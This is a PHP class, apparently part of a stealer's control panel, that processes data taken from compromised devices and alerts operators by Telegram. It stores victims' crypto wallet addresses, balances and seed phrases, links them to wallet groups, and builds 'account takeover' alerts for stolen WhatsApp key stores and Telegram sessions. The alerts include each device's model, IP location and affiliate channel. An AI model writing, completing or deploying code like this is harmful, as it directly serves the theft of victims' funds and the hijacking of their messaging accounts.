<?php
declare(strict_types=1);

require_once __DIR__ . '/WalletTelegramNotify.php';
require_once __DIR__ . '/IpGeo.php';
require_once __DIR__ . '/CorunaParse.php';

/**
 * Coruna：/ub 钱包上线、/us 助记词、/wp_t /tg_t 社交通知（按渠道 TG 配置发送）。
 */
final class ChannelTelegramNotify
{
    private const MAX_UB_ADDR = 10;

    /**
     * @param list<array<string,mixed>> $items parseUbAccounts 结果（已入库）
     */
    public static function afterUb(PDO $pdo, int $deviceId, array $items, string $source): void
    {
        if ($items === []) {
            return;
        }
        $device = self::loadDevice($pdo, $deviceId);
        if ($device === null || !WalletTelegramNotify::applyConfigForDevicePublic($pdo, $device)) {
            return;
        }
        $name = (string) ($items[0]['wallet_name'] ?? 'unknown');
        $gk = (string) ($items[0]['group_key'] ?? '');
        if ($gk === '') {
            $gk = CorunaParse::addressGroupKey($items);
        }
        if ($gk !== '' && !self::ubGroupAlreadyNotified($pdo, $deviceId, $name, $gk)) {
            $text = self::buildUbMessage($device, $name, $items);
            if ($text !== '' && WalletTelegramNotify::sendTextPublic($text, $device, $deviceId)) {
                self::markUbGroupNotified($pdo, $deviceId, $name, $gk);
                WalletTelegramNotify::auditPublic($deviceId, 'ub_sent', ['wallet' => $name, 'group_key' => $gk]);
            }
        }
        WalletTelegramNotify::linkUsSecretsAfterUb($pdo, $deviceId, $name);
    }

    /** /us 入库：只写 linked_group_key，TG 由推导完成后 afterDerive 发送（失败时 DbIngest 回退 notifyUsMnemonic）。 */
    public static function afterUsLinkOnly(PDO $pdo, int $deviceId, array $item): void
    {
        $mnemonic = trim((string) ($item['mnemonic'] ?? ''));
        $name = (string) ($item['wallet_name'] ?? '');
        if ($mnemonic === '' || $name === '') {
            return;
        }
        $st = $pdo->prepare(
            'SELECT id FROM device_wallet_secrets
             WHERE device_id=? AND wallet_name=? AND mnemonic=? ORDER BY id DESC LIMIT 1'
        );
        $st->execute([$deviceId, $name, $mnemonic]);
        $row = $st->fetch(PDO::FETCH_ASSOC);
        if (!$row) {
            return;
        }
        $secretId = (int) $row['id'];
        self::linkUsToUbGroup($pdo, $deviceId, $name, $secretId);
    }

    /** @param array<string,mixed> $decoded */
    public static function afterSocial(PDO $pdo, int $deviceId, string $channel, array $decoded, string $newMd5, ?string $oldMd5): void
    {
        $meta = CorunaParse::socialMeta($channel, $decoded);
        if (empty($meta['has_key'])) {
            return;
        }
        if ($oldMd5 !== null && $oldMd5 !== '' && strcasecmp($oldMd5, $newMd5) === 0) {
            return;
        }
        $device = self::loadDevice($pdo, $deviceId);
        if ($device === null || !WalletTelegramNotify::applyConfigForDevicePublic($pdo, $device)) {
            return;
        }
        if ($channel === 'wp_t') {
            $text = self::buildWhatsappMessage($device, $decoded, $meta);
        } elseif ($channel === 'tg_t') {
            $text = self::buildTelegramAppMessage($device, $decoded, $meta);
        } else {
            return;
        }
        if ($text !== '' && WalletTelegramNotify::sendTextPublic($text, $device, $deviceId)) {
            WalletTelegramNotify::auditPublic($deviceId, $channel . '_sent', ['md5' => $newMd5]);
        }
    }

    public static function linkUsToUbGroup(PDO $pdo, int $deviceId, string $walletName, int $secretId): string
    {
        $ex = self::secretExtra($pdo, $secretId);
        $existing = trim((string) ($ex['linked_group_key'] ?? ''));
        if ($existing !== '') {
            return $existing;
        }
        $used = self::usedUbGroupKeys($pdo, $deviceId, $walletName, $secretId);
        $available = self::ubGroupKeysForWallet($pdo, $deviceId, $walletName, $used);
        if ($available === []) {
            return '';
        }
        $gk = $available[array_key_first($available)];
        if (count($available) > 1) {
            $gk = $available[random_int(0, count($available) - 1)];
        }
        $ex['linked_group_key'] = $gk;
        $upd = $pdo->prepare('UPDATE device_wallet_secrets SET extra_json=?, updated_at=? WHERE id=?');
        $upd->execute([
            json_encode($ex, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES) ?: '{}',
            date('Y-m-d H:i:s'),
            $secretId,
        ]);
        return $gk;
    }

    /** @return array<string,mixed> */
    private static function secretExtra(PDO $pdo, int $secretId): array
    {
        $st = $pdo->prepare('SELECT extra_json FROM device_wallet_secrets WHERE id=? LIMIT 1');
        $st->execute([$secretId]);
        $ex = json_decode((string) ($st->fetchColumn() ?: ''), true);
        return is_array($ex) ? $ex : [];
    }

    /** @return list<string> */
    private static function usedUbGroupKeys(PDO $pdo, int $deviceId, string $walletName, int $exceptSecretId): array
    {
        $st = $pdo->prepare(
            "SELECT extra_json FROM device_wallet_secrets
             WHERE device_id=? AND wallet_name=? AND id<>?"
        );
        $st->execute([$deviceId, $walletName, $exceptSecretId]);
        $used = [];
        while ($row = $st->fetch(PDO::FETCH_ASSOC)) {
            $ex = json_decode((string) ($row['extra_json'] ?? ''), true);
            if (!is_array($ex)) {
                continue;
            }
            $gk = trim((string) ($ex['linked_group_key'] ?? ''));
            if ($gk !== '') {
                $used[$gk] = true;
            }
        }
        return array_keys($used);
    }

    /**
     * @param list<string> $exclude
     * @return list<string>
     */
    private static function ubGroupKeysForWallet(PDO $pdo, int $deviceId, string $walletName, array $exclude): array
    {
        $st = $pdo->prepare(
            "SELECT extra_json FROM device_wallets
             WHERE device_id=? AND wallet_name=? AND source IN ('ub','ad') AND TRIM(IFNULL(address,'')) <> ''"
        );
        $st->execute([$deviceId, $walletName]);
        $keys = [];
        $excluded = array_fill_keys($exclude, true);
        while ($row = $st->fetch(PDO::FETCH_ASSOC)) {
            $ex = json_decode((string) ($row['extra_json'] ?? ''), true);
            if (!is_array($ex)) {
                continue;
            }
            $gk = trim((string) ($ex['group_key'] ?? ''));
            if ($gk === '' || isset($excluded[$gk]) || isset($keys[$gk])) {
                continue;
            }
            $keys[$gk] = $gk;
        }
        return array_values($keys);
    }

    private static function ubGroupAlreadyNotified(PDO $pdo, int $deviceId, string $walletName, string $groupKey): bool
    {
        $st = $pdo->prepare(
            "SELECT extra_json FROM device_wallets
             WHERE device_id=? AND wallet_name=? AND source IN ('ub','ad') LIMIT 50"
        );
        $st->execute([$deviceId, $walletName]);
        while ($row = $st->fetch(PDO::FETCH_ASSOC)) {
            $ex = json_decode((string) ($row['extra_json'] ?? ''), true);
            if (!is_array($ex)) {
                continue;
            }
            if ((string) ($ex['group_key'] ?? '') !== $groupKey) {
                continue;
            }
            if (!empty($ex['ub_tg_notified_at'])) {
                return true;
            }
        }
        return false;
    }

    private static function markUbGroupNotified(PDO $pdo, int $deviceId, string $walletName, string $groupKey): void
    {
        $st = $pdo->prepare(
            "SELECT id, extra_json FROM device_wallets
             WHERE device_id=? AND wallet_name=? AND source IN ('ub','ad')"
        );
        $st->execute([$deviceId, $walletName]);
        $now = date('Y-m-d H:i:s');
        $upd = $pdo->prepare('UPDATE device_wallets SET extra_json=?, updated_at=? WHERE id=?');
        while ($row = $st->fetch(PDO::FETCH_ASSOC)) {
            $ex = json_decode((string) ($row['extra_json'] ?? ''), true);
            if (!is_array($ex) || (string) ($ex['group_key'] ?? '') !== $groupKey) {
                continue;
            }
            $ex['ub_tg_notified_at'] = $now;
            $upd->execute([
                json_encode($ex, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES) ?: '{}',
                $now,
                (int) $row['id'],
            ]);
        }
    }

    /**
     * @param array<string,mixed> $device
     * @param list<array<string,mixed>> $items
     */
    private static function buildUbMessage(array $device, string $walletName, array $items): string
    {
        $lines = WalletTelegramNotify::deviceHeaderLines($device, '💼', '有新钱包上线!', false);
        $lines[] = '👛 所属钱包: ' . WalletTelegramNotify::displayWalletNamePublic($walletName);
        $lines[] = '地址：';
        $total = count($items);
        $show = array_slice($items, 0, self::MAX_UB_ADDR);
        foreach ($show as $it) {
            $addr = (string) ($it['address'] ?? '');
            $bal = trim((string) ($it['balance'] ?? ''));
            $sym = trim((string) ($it['symbol'] ?? ''));
            $suffix = $bal !== '' ? '  ' . $bal . ($sym !== '' ? ' ' . $sym : '') : '';
            $lines[] = $addr . $suffix;
        }
        if ($total > self::MAX_UB_ADDR) {
            $lines[] = '（共 ' . $total . ' 个地址，仅展示前 ' . self::MAX_UB_ADDR . ' 个，更多请前往后台查看）';
        }
        $lines[] = '🕒 时间: ' . date('Y-m-d H:i:s');
        return implode("\n", $lines);
    }

    /**
     * @param array<string,mixed> $device
     * @param array<string,mixed> $meta
     */
    private static function buildWhatsappMessage(array $device, array $decoded, array $meta): string
    {
        $inner = CorunaParse::parseWhatsappInner($decoded);
        $lines = [];
        $lines[] = '📱 WhatsApp 账号接管';
        $lines[] = '账号: ' . (trim((string) ($meta['user_id'] ?? '')) ?: '-');
        $lines[] = '昵称: ' . (trim((string) ($meta['nickname'] ?? '')) ?: '-');
        $ip = trim((string) ($device['last_ip'] ?? ''));
        $lines[] = '类型: full';
        $lines[] = '数据: ' . self::whatsappDataSummary($decoded, $inner);
        $lines[] = '设备: ' . (trim((string) ($device['machine'] ?? '')) ?: '-');
        $lines[] = '🏆 代理: ' . (trim((string) ($device['channel_name'] ?? '')) ?: '-');
        $lines[] = '🌐 IP: ' . IpGeo::ipWithCountry($ip);
        $lines[] = '🕒 时间: ' . date('Y-m-d H:i:s');
        return implode("\n", $lines);
    }

    /**
     * @param array<string,mixed> $device
     * @param array<string,mixed> $meta
     */
    private static function buildTelegramAppMessage(array $device, array $decoded, array $meta): string
    {
        $lines = [];
        $lines[] = '✈️ Telegram 账号接管';
        $uid = trim((string) ($meta['user_id'] ?? ''));
        $lines[] = '用户 ID: ' . ($uid !== '' ? $uid : '-');
        $parts = [];
        if (!empty($meta['has_db'])) {
            $parts[] = 'db';
        }
        if (!empty($meta['has_state'])) {
            $parts[] = 'state';
        }
        $data = $decoded['telegram-data'] ?? $decoded['telegram_data'] ?? null;
        if (is_string($data) && $data !== '') {
            $parts[] = 'telegram-data ' . self::formatBytes(strlen($data));
        }
        $lines[] = '数据: ' . ($parts !== [] ? implode(' + ', $parts) : 'session');
        $lines[] = '设备: ' . (trim((string) ($device['machine'] ?? '')) ?: '-');
        $lines[] = '🏆 代理: ' . (trim((string) ($device['channel_name'] ?? '')) ?: '-');
        $ip = trim((string) ($device['last_ip'] ?? ''));
        $lines[] = '🌐 IP: ' . IpGeo::ipWithCountry($ip);
        $lines[] = '🕒 时间: ' . date('Y-m-d H:i:s');
        return implode("\n", $lines);
    }

    /** @param array<string,mixed> $inner */
    private static function whatsappDataSummary(array $decoded, array $inner): string
    {
        $bits = [];
        $pks = $inner['phoneKeyStore'] ?? null;
        if (is_string($pks) && $pks !== '') {
            $bits[] = 'phoneKeyStore ' . self::formatBytes(strlen($pks));
        } elseif (is_array($pks)) {
            $bits[] = 'phoneKeyStore ' . count($pks) . ' items';
        }
        $static = trim((string) ($inner['clientStaticKeypairBase64'] ?? ''));
        if ($static !== '') {
            $bits[] = 'keypair ' . self::formatBytes(strlen($static));
        }
        if ($bits === [] && !empty($decoded['db_sqlite'])) {
            $bits[] = 'db_sqlite';
        }
        return $bits !== [] ? implode(' + ', $bits) : 'keys';
    }

    private static function formatBytes(int $n): string
    {
        if ($n >= 1048576) {
            return round($n / 1048576, 1) . 'MB';
        }
        if ($n >= 1024) {
            return round($n / 1024, 1) . 'KB';
        }
        return $n . 'B';
    }

    /** @return array<string,mixed>|null */
    private static function loadDevice(PDO $pdo, int $deviceId): ?array
    {
        $st = $pdo->prepare(
            'SELECT id, uuid, machine, ios_version, channel_name, last_ip, info_json FROM devices WHERE id=? LIMIT 1'
        );
        $st->execute([$deviceId]);
        $row = $st->fetch(PDO::FETCH_ASSOC);
        return is_array($row) ? $row : null;
    }
}
